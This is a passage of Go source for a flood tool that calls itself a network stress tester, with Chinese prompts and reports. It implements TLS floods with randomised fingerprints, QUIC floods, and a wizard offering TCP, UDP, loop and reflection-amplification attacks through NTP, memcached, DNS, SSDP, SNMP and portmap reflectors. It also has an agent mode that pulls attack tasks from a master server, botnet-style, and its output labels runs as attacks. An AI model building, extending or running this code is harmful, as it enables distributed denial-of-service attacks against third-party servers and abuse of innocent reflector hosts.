		limiter = rate.NewLimiter(rate.Limit(flags.RateLimit), 10)
	}

	var wg sync.WaitGroup
	for i := 0; i < flags.Concurrency; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			loopWorker(ctx, targetIP, reflectors, limiter)
		}()
	}
	wg.Wait()
}

func randomTLSConfig(sni string) *tls.Config {
	allCipherSuites := []uint16{
		tls.TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256,
		tls.TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,
		tls.TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256,
		tls.TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384,
		tls.TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305_SHA256,
		tls.TLS_ECDHE_ECDSA_WITH_CHACHA20_POLY1305_SHA256,
	}

	allCurves := []tls.CurveID{
		tls.CurveP256,
		tls.CurveP384,
		tls.X25519,
	}

	selectedCiphers := make([]uint16, len(allCipherSuites))
	copy(selectedCiphers, allCipherSuites)
	randMu.Lock()
	for i := len(selectedCiphers) - 1; i > 0; i-- {
		j := rand.Intn(i + 1)
		selectedCiphers[i], selectedCiphers[j] = selectedCiphers[j], selectedCiphers[i]
	}
	n := 3 + rand.Intn(len(selectedCiphers)-3+1)
	if n > len(selectedCiphers) {
		n = len(selectedCiphers)
	}
	selectedCiphers = selectedCiphers[:n]
	randMu.Unlock()

	selectedCurves := make([]tls.CurveID, len(allCurves))
	copy(selectedCurves, allCurves)
	randMu.Lock()
	for i := len(selectedCurves) - 1; i > 0; i-- {
		j := rand.Intn(i + 1)
		selectedCurves[i], selectedCurves[j] = selectedCurves[j], selectedCurves[i]
	}
	m := 2 + rand.Intn(len(selectedCurves)-2+1)
	if m > len(selectedCurves) {
		m = len(selectedCurves)
	}
	selectedCurves = selectedCurves[:m]
	randMu.Unlock()

	return &tls.Config{
		ServerName:         sni,
		InsecureSkipVerify: true,
		CipherSuites:       selectedCiphers,
		CurvePreferences:   selectedCurves,
		MinVersion:         tls.VersionTLS12,
		MaxVersion:         tls.VersionTLS13,
	}
}

func tlsFloodWorker(ctx context.Context) {
	sni := flags.TLSSni
	if sni == "" {
		sni = flags.Target
	}

	var limiter *rate.Limiter
	if flags.RateLimit > 0 {
		limiter = rate.NewLimiter(rate.Limit(flags.RateLimit), 10)
	}

	for {
		select {
		case <-ctx.Done():
			return
		default:
			if limiter != nil {
				if err := limiter.Wait(ctx); err != nil {
					continue
				}
			}

			var config *tls.Config
			if flags.TLSRandomize {
				config = randomTLSConfig(sni)
			} else {
				config = &tls.Config{
					ServerName:         sni,
					InsecureSkipVerify: true,
				}
			}

			conn, err := tls.Dial("tcp", fmt.Sprintf("%s:%d", flags.Target, flags.Port), config)
			if err != nil {
				atomic.AddInt64(&failed, 1)
			} else {
				atomic.AddInt64(&sentPackets, 1)
				atomic.AddInt64(&sentBytes, 512)
				conn.Close()
			}
			time.Sleep(1 * time.Millisecond)
		}
	}
}

func runTLSFlood(ctx context.Context) {
	var wg sync.WaitGroup
	for i := 0; i < flags.Concurrency; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			tlsFloodWorker(ctx)
		}()
	}
	wg.Wait()
}

func quicWorker(ctx context.Context) {
	sni := flags.TLSSni
	if sni == "" {
		sni = flags.Target
	}

	tlsConf := &tls.Config{
		InsecureSkipVerify: true,
		ServerName:         sni,
		NextProtos:         []string{"hq-interop", "h3"},
	}

	var limiter *rate.Limiter
	if flags.RateLimit > 0 {
		limiter = rate.NewLimiter(rate.Limit(flags.RateLimit), 10)
	}

	payload := getRandomPayload(flags.PacketSize)
	defer putPayload(payload)

	for {
		select {
		case <-ctx.Done():
			return
		default:
			if limiter != nil {
				if err := limiter.Wait(ctx); err != nil {
					continue
				}
			}

			conn, err := quic.DialAddr(ctx, fmt.Sprintf("%s:%d", flags.Target, flags.Port), tlsConf, nil)
			if err != nil {
				atomic.AddInt64(&failed, 1)
				time.Sleep(50 * time.Millisecond)
				continue
			}

			stream, err := conn.OpenStreamSync(ctx)
			if err != nil {
				atomic.AddInt64(&failed, 1)
				conn.CloseWithError(0, "")
				time.Sleep(50 * time.Millisecond)
				continue
			}

			_, err = stream.Write(payload)
			stream.Close()
			conn.CloseWithError(0, "")

			if err != nil {
				atomic.AddInt64(&failed, 1)
			} else {
				atomic.AddInt64(&sentPackets, 1)
				atomic.AddInt64(&sentBytes, int64(len(payload)))
			}
			time.Sleep(10 * time.Millisecond)
		}
	}
}

func runQUIC(ctx context.Context) {
	var wg sync.WaitGroup
	for i := 0; i < flags.Concurrency; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			quicWorker(ctx)
		}()
	}
	wg.Wait()
}

type Task struct {
	Target       string `json:"target"`
	Port         int    `json:"port"`
	Mode         string `json:"mode"`
	Concurrency  int    `json:"concurrency"`
	Duration     int    `json:"duration"`
	PacketSize   int    `json:"packetSize"`
	RateLimit    int    `json:"rateLimit"`
	HTTPMethod   string `json:"httpMethod"`
	HTTPPath     string `json:"httpPath"`
	TLS          bool   `json:"tls"`
	HTTP2        bool   `json:"http2"`
	ReflectType  string `json:"reflectType"`
	TLSSni       string `json:"tlsSni"`
	TLSRandomize bool   `json:"tlsRandomize"`
	IOUring      bool   `json:"ioUring"`
	AFXDP        bool   `json:"afXDP"`
	QUIC         bool   `json:"quic"`
	TotalTraffic int64  `json:"totalTraffic"`
}

func executeTask(task Task) {
	atomic.StoreInt64(&sentPackets, 0)
	atomic.StoreInt64(&sentBytes, 0)
	atomic.StoreInt64(&failed, 0)

	ctx, cancel := context.WithTimeout(context.Background(), time.Duration(task.Duration)*time.Second)
	defer cancel()

	go statsPrinter(ctx)

	switch task.Mode {
	case "tcp":
		runTCP(ctx)
	case "udp":
		runUDP(ctx)
	case "http":
		runHTTP(ctx)
	case "reflect":
		runReflect(ctx)
	case "loop":
		runLoop(ctx)
	case "tlsflood":
		runTLSFlood(ctx)
	case "quic":
		runQUIC(ctx)
	default:
		fmt.Printf("未知模式: %s\n", task.Mode)
	}
}

func runAgent() {
	fmt.Printf("[Agent] 连接 Master: %s\n", flags.MasterAddr)
	client := &http.Client{Timeout: 10 * time.Second}
	for {
		resp, err := client.Get(flags.MasterAddr + "/task")
		if err != nil {
			fmt.Printf("[Agent] 获取任务失败: %v\n", err)
			time.Sleep(5 * time.Second)
			continue
		}
		if resp.StatusCode == http.StatusNoContent {
			resp.Body.Close()
			time.Sleep(5 * time.Second)
			continue
		}
		var task Task
		if err := json.NewDecoder(resp.Body).Decode(&task); err != nil {
			resp.Body.Close()
			fmt.Printf("[Agent] 解析任务失败: %v\n", err)
			time.Sleep(5 * time.Second)
			continue
		}
		resp.Body.Close()

		fmt.Printf("[Agent] 执行任务: %+v\n", task)
		executeTask(task)

		result := map[string]interface{}{
			"target":      task.Target,
			"sentPackets": atomic.LoadInt64(&sentPackets),
			"sentBytes":   atomic.LoadInt64(&sentBytes),
			"failed":      atomic.LoadInt64(&failed),
			"timestamp":   time.Now().Unix(),
		}
		data, _ := json.Marshal(result)
		client.Post(flags.MasterAddr+"/result", "application/json", bytes.NewReader(data))
	}
}

func runMultiProcess() {
	if flags.Processes == 0 {
		flags.Processes = runtime.NumCPU()
	}

	fmt.Printf("=== 现代网络压力测试工具 (多进程模式) ===\n")
	fmt.Printf("目标: %s:%d | 模式: %s | 进程: %d | 每进程并发: %d | 时长: %ds\n",
		flags.Target, flags.Port, flags.Mode, flags.Processes, flags.Concurrency, flags.Duration)

	var wg sync.WaitGroup
	for i := 0; i < flags.Processes; i++ {
		wg.Add(1)
		go func(processID int) {
			defer wg.Done()

			args := []string{
				"-target", flags.Target,
				"-port", strconv.Itoa(flags.Port),
				"-mode", flags.Mode,
				"-conn", strconv.Itoa(flags.Concurrency),
				"-time", strconv.Itoa(flags.Duration),
				"-size", strconv.Itoa(flags.PacketSize),
				"-rate", strconv.Itoa(flags.RateLimit),
			}

			if flags.ProxyFile != "" {
				args = append(args, "-proxyfile", flags.ProxyFile)
			}
			if flags.RandomPort {
				args = append(args, "-randomport")
			}
			if flags.Adaptive {
				args = append(args, "-adaptive")
			}
			if flags.HTTPMethod != "GET" {
				args = append(args, "-http-method", flags.HTTPMethod)
			}
			if flags.HTTPPath != "/" {
				args = append(args, "-http-path", flags.HTTPPath)
			}
			if flags.TLS {
				args = append(args, "-tls")
			}
			if flags.HTTP2 {
				args = append(args, "-http2")
			}
			if flags.ReflectType != "ntp" {
				args = append(args, "-reflect-type", flags.ReflectType)
			}
			if flags.ReflectorFile != "" {
				args = append(args, "-reflector-list", flags.ReflectorFile)
			}
			if flags.TLSSni != "" {
				args = append(args, "-tls-sni", flags.TLSSni)
			}
			if !flags.TLSRandomize {
				args = append(args, "-tls-randomize=false")
			}
			if flags.QUIC {
				args = append(args, "-quic")
			}

			args = append(args, "-processes=1")

			cmd := exec.Command(os.Args[0], args...)
			cmd.Stdout = os.Stdout
			cmd.Stderr = os.Stderr

			if flags.CPUAffinity && runtime.GOOS == "linux" {
				cmd.SysProcAttr = &syscall.SysProcAttr{}
			}

			if err := cmd.Start(); err != nil {
				fmt.Printf("启动进程 %d 失败: %v\n", processID, err)
				return
			}

			cmd.Wait()
		}(i)
	}

	wg.Wait()
}

func runSingle() {
	if flags.Processes > 1 {
		runMultiProcess()
		return
	}

	fmt.Println("=== 现代网络压力测试工具 ===")
	fmt.Printf("目标: %s:%d | 模式: %s | 并发: %d | 时长: %ds\n", flags.Target, flags.Port, flags.Mode, flags.Concurrency, flags.Duration)

	ctx, cancel := context.WithTimeout(context.Background(), time.Duration(flags.Duration)*time.Second)
	defer cancel()

	if flags.TotalTraffic > 0 {
		go func() {
			ticker := time.NewTicker(500 * time.Millisecond)
			defer ticker.Stop()
			for {
				select {
				case <-ctx.Done():
					return
				case <-ticker.C:
					if atomic.LoadInt64(&sentBytes) >= flags.TotalTraffic {
						fmt.Println("\n已达到总流量限制，停止攻击")
						cancel()
						return
					}
				}
			}
		}()
	}

	sigChan := make(chan os.Signal, 1)
	if runtime.GOOS == "windows" {
		signal.Notify(sigChan, os.Interrupt)
	} else {
		signal.Notify(sigChan, syscall.SIGINT, syscall.SIGTERM)
	}
	go func() {
		<-sigChan
		fmt.Println("\n收到中断信号，正在停止...")
		cancel()
	}()

	startTime = time.Now()
	go statsPrinter(ctx)

	switch flags.Mode {
	case "tcp":
		runTCP(ctx)
	case "udp":
		runUDP(ctx)
	case "http":
		runHTTP(ctx)
	case "reflect":
		runReflect(ctx)
	case "loop":
		runLoop(ctx)
	case "tlsflood":
		runTLSFlood(ctx)
	case "quic":
		runQUIC(ctx)
	default:
		fmt.Printf("未知模式: %s\n", flags.Mode)
	}

	fmt.Println("攻击结束。")

	report := generateReport()
	fmt.Println(report.TextReport())

	if flags.ReportFile != "" {
		err := report.SaveToFile(flags.ReportFile, flags.ReportFormat)
		if err != nil {
			fmt.Printf("保存报告失败: %v\n", err)
		} else {
			fmt.Printf("报告已保存到: %s\n", flags.ReportFile)
		}
	}
}

// ============ 向导配置功能 ============

func runWizard() {
	fmt.Println("==============================================")
	fmt.Println("          现代网络压力测试工具 - 配置向导")
	fmt.Println("==============================================")
	fmt.Println("请按照提示配置压测参数，按回车使用默认值")
	fmt.Println("==============================================\n")

	scanner := bufio.NewScanner(os.Stdin)

	fmt.Println("[目标 IP 或域名]")
	fmt.Println("  提示: 例如 example.com 或 192.168.1.1")
	for {
		fmt.Print("  输入: ")
		scanner.Scan()
		flags.Target = strings.TrimSpace(scanner.Text())
		if flags.Target != "" {
			fmt.Printf("  ✅ 已设置: %s\n", flags.Target)
			break
		}
		fmt.Println("  ❌ 请输入目标地址")
	}

	fmt.Println("\n[目标端口]")
	fmt.Println("  提示: 例如 80 (HTTP), 443 (HTTPS)")
	fmt.Printf("  默认值: %d\n", 80)
	for {
		fmt.Print("  输入: ")
		scanner.Scan()
		input := strings.TrimSpace(scanner.Text())
		if input == "" {
			flags.Port = 80
		} else {
			port, err := strconv.Atoi(input)
			if err != nil || port <= 0 || port > 65535 {
				fmt.Println("  ❌ 请输入有效的端口号")
				continue
			}
			flags.Port = port
		}
		fmt.Printf("  ✅ 已设置: %d\n", flags.Port)
		break
	}

	fmt.Println("\n[压测模式]")
	fmt.Println("  选项: tcp, udp, http, reflect, loop, tlsflood, quic")
	fmt.Println("  说明: tcp=TCP洪水 | udp=UDP洪水 | http=HTTP请求 | reflect=反射放大 | loop=Loop攻击 | tlsflood=TLS洪水 | quic=QUIC协议")
	fmt.Printf("  默认值: %s\n", "tcp")
	modes := []string{"tcp", "udp", "http", "reflect", "loop", "tlsflood", "quic"}
	for {
		fmt.Print("  输入: ")
		scanner.Scan()
		input := strings.TrimSpace(scanner.Text())
		if input == "" {
			flags.Mode = "tcp"
		} else {
			found := false
			for _, m := range modes {
				if m == input {
					flags.Mode = input
					found = true
					break
				}
			}
			if !found {
				fmt.Println("  ❌ 无效模式，请从选项中选择")
				continue
			}
		}
		fmt.Printf("  ✅ 已设置: %s\n", flags.Mode)
		break
	}

	fmt.Println("\n[并发数]")
	fmt.Println("  提示: 同时发起的连接/请求数")
	fmt.Printf("  默认值: %d\n", 100)
	for {
		fmt.Print("  输入: ")
		scanner.Scan()
		input := strings.TrimSpace(scanner.Text())
		if input == "" {
			flags.Concurrency = 100
		} else {
			n, err := strconv.Atoi(input)
			if err != nil || n <= 0 {
				fmt.Println("  ❌ 请输入正整数")
				continue
			}
			flags.Concurrency = n
		}
		fmt.Printf("  ✅ 已设置: %d\n", flags.Concurrency)
		break
	}

	fmt.Println("\n[持续时间(秒)]")
	fmt.Println("  提示: 压测持续时间")
	fmt.Printf("  默认值: %d\n", 10)
	for {
		fmt.Print("  输入: ")
		scanner.Scan()
		input := strings.TrimSpace(scanner.Text())
		if input == "" {
			flags.Duration = 10
		} else {
			n, err := strconv.Atoi(input)
			if err != nil || n <= 0 {
				fmt.Println("  ❌ 请输入正整数")
				continue
			}
			flags.Duration = n
		}
		fmt.Printf("  ✅ 已设置: %d 秒\n", flags.Duration)
		break
	}

	fmt.Println("\n[数据包大小(字节)]")
	fmt.Println("  提示: 每个数据包的大小")
	fmt.Printf("  默认值: %d\n", 1024)
	for {
		fmt.Print("  输入: ")
		scanner.Scan()
		input := strings.TrimSpace(scanner.Text())
		if input == "" {
			flags.PacketSize = 1024
		} else {
			n, err := strconv.Atoi(input)
			if err != nil || n <= 0 {
				fmt.Println("  ❌ 请输入正整数")
				continue
			}
			flags.PacketSize = n
		}
		fmt.Printf("  ✅ 已设置: %d 字节\n", flags.PacketSize)
		break
	}

	fmt.Println("\n[速率限制(pps)]")
	fmt.Println("  提示: 每秒最大发送包数，0表示不限制")
	fmt.Printf("  默认值: %d\n", 0)
	for {
		fmt.Print("  输入: ")
		scanner.Scan()
		input := strings.TrimSpace(scanner.Text())
		if input == "" {
			flags.RateLimit = 0
		} else {
			n, err := strconv.Atoi(input)
			if err != nil || n < 0 {
				fmt.Println("  ❌ 请输入非负整数")
				continue
			}
			flags.RateLimit = n
		}
		fmt.Printf("  ✅ 已设置: %d pps\n", flags.RateLimit)
		break
	}

	if flags.Mode == "http" || flags.Mode == "tlsflood" {
		fmt.Println("\n--- HTTP/TLS 高级配置 ---")

		fmt.Println("\n[启用 TLS]")
		fmt.Println("  提示: 是否使用 HTTPS")
		fmt.Printf("  默认值: %s\n", "否")
		fmt.Print("  输入 (是/否): ")
		scanner.Scan()
		input := strings.TrimSpace(scanner.Text())
		if input == "" {
			input = "否"
		}
		flags.TLS = strings.ToLower(input) == "是" || strings.ToLower(input) == "yes" || input == "y"
		fmt.Printf("  ✅ TLS: %v\n", flags.TLS)

		if flags.TLS {
			fmt.Print("\n  TLS SNI (可选): ")
			scanner.Scan()
			flags.TLSSni = strings.TrimSpace(scanner.Text())
			if flags.TLSSni == "" {
				flags.TLSSni = flags.Target
			}
			fmt.Printf("  ✅ SNI: %s\n", flags.TLSSni)
		}
	}

	if flags.Mode == "reflect" {
		fmt.Println("\n--- 反射攻击配置 ---")
		reflectOptions := []string{"ntp", "memcached", "dns", "ssdp", "snmp", "portmap"}
		fmt.Printf("反射类型选项: %s\n", strings.Join(reflectOptions, ", "))
		fmt.Print("反射类型 (默认: ntp): ")
		scanner.Scan()
		input := strings.TrimSpace(scanner.Text())
		if input == "" {
			input = "ntp"
		}
		flags.ReflectType = input
		fmt.Printf("  ✅ 反射类型: %s\n", flags.ReflectType)

		fmt.Print("反射器列表文件路径 (可选): ")
		scanner.Scan()
		flags.ReflectorFile = strings.TrimSpace(scanner.Text())
		if flags.ReflectorFile != "" {
			fmt.Printf("  ✅ 反射器文件: %s\n", flags.ReflectorFile)
		}
	}

	fmt.Println("\n==============================================")
	fmt.Println("                    配置摘要")
	fmt.Println("==============================================")
	fmt.Printf("目标: %s:%d\n", flags.Target, flags.Port)
	fmt.Printf("模式: %s\n", flags.Mode)
	fmt.Printf("并发: %d\n", flags.Concurrency)
	fmt.Printf("时长: %d 秒\n", flags.Duration)
	fmt.Printf("包大小: %d 字节\n", flags.PacketSize)
	if flags.RateLimit > 0 {
		fmt.Printf("速率限制: %d pps\n", flags.RateLimit)
	}
	if flags.TLS {
		fmt.Printf("TLS: 启用 (SNI: %s)\n", flags.TLSSni)
	}

	fmt.Print("\n确认开始压测? (是/否): ")
	scanner.Scan()
	confirm := strings.ToLower(strings.TrimSpace(scanner.Text()))
	if confirm != "是" && confirm != "yes" && confirm != "y" {
		fmt.Println("已取消")
		return
	}

	runSingle()
}

// ============ 压测报告功能 ============

type TestReport struct {
	StartTime     time.Time
	EndTime       time.Time
	Duration      time.Duration
	Target        string
	Port          int
	Mode          string
	Concurrency   int
	PacketSize    int
	RateLimit     int
	SentPackets   int64
	SentBytes     int64
	FailedPackets int64
	AvgPPS        float64
	AvgBPS        float64
	SuccessRate   float64
	SystemInfo    SystemInfo
	Metrics       []MetricSample
}

type SystemInfo struct {
	OS        string
	Arch      string
	CPUCount  int
	MemoryMB  uint64
	GoVersion string
}

type MetricSample struct {
	Timestamp time.Time
	Packets   int64
	Bytes     int64
	Failed    int64
}

var metricSamples []MetricSample

func recordMetric() {
	sample := MetricSample{
		Timestamp: time.Now(),
		Packets:   atomic.LoadInt64(&sentPackets),
		Bytes:     atomic.LoadInt64(&sentBytes),
		Failed:    atomic.LoadInt64(&failed),
	}
	metricSamples = append(metricSamples, sample)
}

func generateReport() *TestReport {
	endTime := time.Now()
	duration := endTime.Sub(startTime)

	sent := atomic.LoadInt64(&sentPackets)
	bytes := atomic.LoadInt64(&sentBytes)
	fail := atomic.LoadInt64(&failed)

	avgPPS := float64(sent) / duration.Seconds()
	avgBPS := float64(bytes) / duration.Seconds()
	successRate := 100.0
	if sent+fail > 0 {
		successRate = float64(sent) / float64(sent+fail) * 100
	}

	var memStats runtime.MemStats
	runtime.ReadMemStats(&memStats)

	report := &TestReport{
		StartTime:     startTime,
		EndTime:       endTime,
		Duration:      duration,
		Target:        flags.Target,
		Port:          flags.Port,
		Mode:          flags.Mode,
		Concurrency:   flags.Concurrency,
		PacketSize:    flags.PacketSize,
		RateLimit:     flags.RateLimit,
		SentPackets:   sent,
		SentBytes:     bytes,
		FailedPackets: fail,
		AvgPPS:        avgPPS,
		AvgBPS:        avgBPS,
		SuccessRate:   successRate,
		SystemInfo: SystemInfo{
			OS:        runtime.GOOS,
			Arch:      runtime.GOARCH,
			CPUCount:  runtime.NumCPU(),
			MemoryMB:  memStats.TotalAlloc / 1024 / 1024,
			GoVersion: runtime.Version(),
		},
		Metrics: metricSamples,
	}

	return report
}

func (r *TestReport) TextReport() string {
	var buf bytes.Buffer
	w := tabwriter.NewWriter(&buf, 0, 0, 2, ' ', 0)

	fmt.Fprintln(w, "==============================================")
	fmt.Fprintln(w, "           现代网络压力测试报告")
	fmt.Fprintln(w, "==============================================")
	fmt.Fprintln(w)

	fmt.Fprintln(w, "[测试配置]")
	fmt.Fprintf(w, "目标地址:\t%s:%d\n", r.Target, r.Port)
	fmt.Fprintf(w, "测试模式:\t%s\n", r.Mode)
	fmt.Fprintf(w, "并发数:\t%d\n", r.Concurrency)
	fmt.Fprintf(w, "测试时长:\t%s\n", r.Duration)
	fmt.Fprintf(w, "数据包大小:\t%d 字节\n", r.PacketSize)
	if r.RateLimit > 0 {
		fmt.Fprintf(w, "速率限制:\t%d pps\n", r.RateLimit)
	}
	fmt.Fprintln(w)

	fmt.Fprintln(w, "[测试结果]")
	fmt.Fprintf(w, "发送数据包:\t%d\n", r.SentPackets)
	fmt.Fprintf(w, "发送字节:\t%.2f MB\n", float64(r.SentBytes)/1024/1024)
	fmt.Fprintf(w, "失败数据包:\t%d\n", r.FailedPackets)
	fmt.Fprintf(w, "平均速率:\t%.2f pps\n", r.AvgPPS)
	fmt.Fprintf(w, "平均带宽:\t%.2f Mbps\n", r.AvgBPS*8/1024/1024)
	fmt.Fprintf(w, "成功率:\t%.2f%%\n", r.SuccessRate)
	fmt.Fprintln(w)

	fmt.Fprintln(w, "[系统信息]")
	fmt.Fprintf(w, "操作系统:\t%s/%s\n", r.SystemInfo.OS, r.SystemInfo.Arch)
	fmt.Fprintf(w, "CPU核心数:\t%d\n", r.SystemInfo.CPUCount)
	fmt.Fprintf(w, "内存分配:\t%d MB\n", r.SystemInfo.MemoryMB)
	fmt.Fprintf(w, "Go版本:\t%s\n", r.SystemInfo.GoVersion)
	fmt.Fprintln(w)

	fmt.Fprintln(w, "==============================================")

	w.Flush()
	return buf.String()
}

func (r *TestReport) JSONReport() (string, error) {
	data, err := json.MarshalIndent(r, "", "  ")
	if err != nil {
		return "", err
	}
	return string(data), nil
}

func (r *TestReport) HTMLReport() (string, error) {
	const htmlTemplate = `
<!DOCTYPE html>
<html lang="zh-CN">
<head>
    <meta charset="UTF-8">
    <title>网络压力测试报告</title>
    <style>
        body { font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif; max-width: 900px; margin: 0 auto; padding: 20px; }
        .header { background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; padding: 20px; border-radius: 8px; }
        .section { margin-top: 20px; padding: 15px; background: #f8f9fa; border-radius: 8px; }
        .section h3 { margin-top: 0; color: #333; }
        .stat-row { display: flex; justify-content: space-between; padding: 8px 0; border-bottom: 1px solid #e9ecef; }
        .stat-label { color: #666; }
        .stat-value { font-weight: 600; color: #333; }
        .success { color: #28a745; }
        .warning { color: #ffc107; }
        .danger { color: #dc3545; }
        .metrics { width: 100%; border-collapse: collapse; }
        .metrics th, .metrics td { border: 1px solid #dee2e6; padding: 8px; text-align: left; }
        .metrics th { background: #e9ecef; }
    </style>
</head>
<body>
    <div class="header">
        <h1>网络压力测试报告</h1>
        <p>生成时间: {{.EndTime.Format "2006-01-02 15:04:05"}}</p>
    </div>
    
    <div class="section">
        <h3>📋 测试配置</h3>
        <div class="stat-row"><span class="stat-label">目标地址</span><span class="stat-value">{{.Target}}:{{.Port}}</span></div>
        <div class="stat-row"><span class="stat-label">测试模式</span><span class="stat-value">{{.Mode}}</span></div>
        <div class="stat-row"><span class="stat-label">并发数</span><span class="stat-value">{{.Concurrency}}</span></div>
        <div class="stat-row"><span class="stat-label">测试时长</span><span class="stat-value">{{.Duration}}</span></div>
        <div class="stat-row"><span class="stat-label">数据包大小</span><span class="stat-value">{{.PacketSize}} 字节</span></div>
        {{if .RateLimit}}<div class="stat-row"><span class="stat-label">速率限制</span><span class="stat-value">{{.RateLimit}} pps</span></div>{{end}}
    </div>
    
    <div class="section">
        <h3>📊 测试结果</h3>
        <div class="stat-row"><span class="stat-label">发送数据包</span><span class="stat-value">{{.SentPackets}}</span></div>
        <div class="stat-row"><span class="stat-label">发送字节</span><span class="stat-value">{{printf "%.2f" (float64 .SentBytes / 1024 / 1024)}} MB</span></div>
        <div class="stat-row"><span class="stat-label">失败数据包</span><span class="stat-value danger">{{.FailedPackets}}</span></div>
        <div class="stat-row"><span class="stat-label">平均速率</span><span class="stat-value">{{printf "%.2f" .AvgPPS}} pps</span></div>
        <div class="stat-row"><span class="stat-label">平均带宽</span><span class="stat-value">{{printf "%.2f" (.AvgBPS * 8 / 1024 / 1024)}} Mbps</span></div>
        <div class="stat-row"><span class="stat-label">成功率</span><span class="stat-value success">{{printf "%.2f" .SuccessRate}}%</span></div>
    </div>
    
    <div class="section">
        <h3>💻 系统信息</h3>
        <div class="stat-row"><span class="stat-label">操作系统</span><span class="stat-value">{{.SystemInfo.OS}}/{{.SystemInfo.Arch}}</span></div>
        <div class="stat-row"><span class="stat-label">CPU核心数</span><span class="stat-value">{{.SystemInfo.CPUCount}}</span></div>
        <div class="stat-row"><span class="stat-label">内存分配</span><span class="stat-value">{{.SystemInfo.MemoryMB}} MB</span></div>
        <div class="stat-row"><span class="stat-label">Go版本</span><span class="stat-value">{{.SystemInfo.GoVersion}}</span></div>
    </div>
</body>
</html>`

	tpl, err := template.New("report").Parse(htmlTemplate)
	if err != nil {
		return "", err
	}

	var buf bytes.Buffer
	err = tpl.Execute(&buf, r)
	if err != nil {
		return "", err
	}
	return buf.String(), nil
}

func (r *TestReport) SaveToFile(path, format string) error {
	var content string
	var err error

	switch strings.ToLower(format) {
	case "json":
		content, err = r.JSONReport()
	case "html":
		content, err = r.HTMLReport()
	case "text", "":
	default:
		content = r.TextReport()
	}

	if err != nil {
		return err
	}

	return os.WriteFile(path, []byte(content), 0644)
}
